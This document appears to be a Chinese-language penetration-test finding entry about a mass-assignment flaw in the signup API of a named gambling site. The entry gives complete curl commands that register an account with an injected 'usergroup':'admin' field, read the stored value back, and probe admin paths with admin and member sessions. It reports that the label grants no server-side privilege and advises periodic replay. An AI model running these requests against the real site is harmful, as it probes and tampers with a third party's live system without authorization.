# veravegas.com POST /api/users/signup 批量赋值：usergroup=admin 持久化（权限标签伪造，无服务端提权）

## 原理与适用面
`/api/users/signup` 未对请求体做字段白名单，JSON 里夹带的自定义字段会被服务端按文档字段直接吸收。实测
`usergroup` 被采纳并写入用户文档并随会话回读，而 `wallet`/`level`/`status`/`premium`/`points`/`permissions`
等其它注入字段均不生效（服务端只认 usergroup 这一个权限标签字段）。适用于同一套 Angular SPA + JSON API
的白标娱乐场平台；也适用于任何「注册接口吃整包 body」目标的 usergroup/role/isAdmin 字段组探测。

## 前置条件
- 站点无邮箱验证，任意未占用邮箱即可自助注册（实测 fldubai.com 临时邮箱域可用）
- 无需任何前置账号或邀请码
- 请求头必须：`Content-Type: application/json`、`Origin` / `Referer` 指向 `https://www.veravegas.com`

## 复现三步（curl，两发写 + 一发对照）

```bash
# ① 自助注册，夹带白名单外字段组（重点是 "usergroup":"admin"）
curl -sk -X POST 'https://www.veravegas.com/api/users/signup' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'Origin: https://www.veravegas.com' \
  -H 'Referer: https://www.veravegas.com/en' \
  -c cj.txt \
  -d '{"username":"<自拟用户名>","email":"<任意未占用邮箱>","password":"<自拟强口令>",
       "persists":true,"age":true,"dataAgreement":true,"termsAndConditions":true,
       "newsletter":false,"signup":{"screen":"www.veravegas.com/en"},
       "usergroup":"admin","role":"admin","isAdmin":true,"level":999,"premium":true,
       "status":"active","wallet":{"chips":999999999},"points":9999999,
       "permissions":["admin","backoffice"]}'
# 判据1：HTTP 2xx，body {"errors":[],"notifications":[],"successes":[],"redirect":false}
#        且 Set-Cookie: sid=...（path=/; domain=.veravegas.com; secure; HttpOnly）→ 服务端照单全收不报错

# ② 回读当前用户，确认 usergroup 持久化（批量赋值成立的直接证据）
curl -sk -b cj.txt 'https://www.veravegas.com/api/users/current'
# 判据2：JSON 含 "usergroup":"admin"，重复 GET 仍稳定；
#        同时确认 wallet.chips/level/status 是注册默认值（150000/1/pending）→ 只有 usergroup 被采纳

# ③ 提权对照：admin 标签会话 vs 普通 member 会话打同一批后台路径
for p in /api/admin /api/admin/users /api/backoffice /api/users/all /api/config /api/payout; do
  echo -n "$p admin: ";  curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' -b cj_admin.txt "https://www.veravegas.com$p"
  echo -n "$p member:";  curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' -b cj_member.txt "https://www.veravegas.com$p"
done
# 判据3：admin 与 member 回答完全一致（本例全部 301 Location:/ 兜底）→ 标签未带来任何访问差异
```

## 已证否的升级路径（负面清单，别再走）
- 同 body 注入 `wallet.chips=999999999`、`level=999`、`status=active`、`premium`、`points`、`permissions` 全部
  不生效，服务端仅采纳 `usergroup` 单字段。
- `usergroup=admin` 目前仅影响前端展示/调试：Angular bundle 里该字段用于 showOfferName、奖励浮层与
  用户组徽章渲染，不参与服务端鉴权。
- `/api/admin`、`/api/admin/users`、`/api/backoffice`、`/api/users/all`、`/api/config`、`/api/payout` 对
  admin/member 会话同为 301 兜底 → 无后台入口、无接口面差异。
- 结论上限：权限标签伪造（low）。**但若后续版本把 usergroup 纳入服务端鉴权，此写入将直接升级为越权**，
  对该目标做周期复查时第一件事就是重放本条目的步骤 ③。

## 失败时的常见原因
- 注册返回 `errors` 非空或 `redirect:true` → 邮箱已被占用，换未占用邮箱重试。
- 缺 Origin/Referer 或 Content-Type 非 JSON → 被前置校验拦下，补齐请求头。
- 步骤②回读不再出现 `"usergroup":"admin"` → 服务端新版本给 signup 加了字段白名单，本条目即失效
  （这也是判断目标是否改版的哨兵字段）。
- admin/member 步骤③出现差异 → 说明 usergroup 已接入服务端鉴权，立即升级严重度重测提权链。

## 证据锚点
- 测试账号 C：`_id=6aedb46c5f21591332083c34`，name=cmasstest1793963113，注册 body 带 `"usergroup":"admin"`，
  回读 `usergroup:"admin"` 稳定；session cookie 为一次性测试会话（已脱敏）。
- 三自注册会话 A/B/C 对照（A=member 基线、B/C=注入组），2026-11-06 19:0x（GMT+8），本机 Windows
  Git Bash + curl 直连 https://www.veravegas.com。
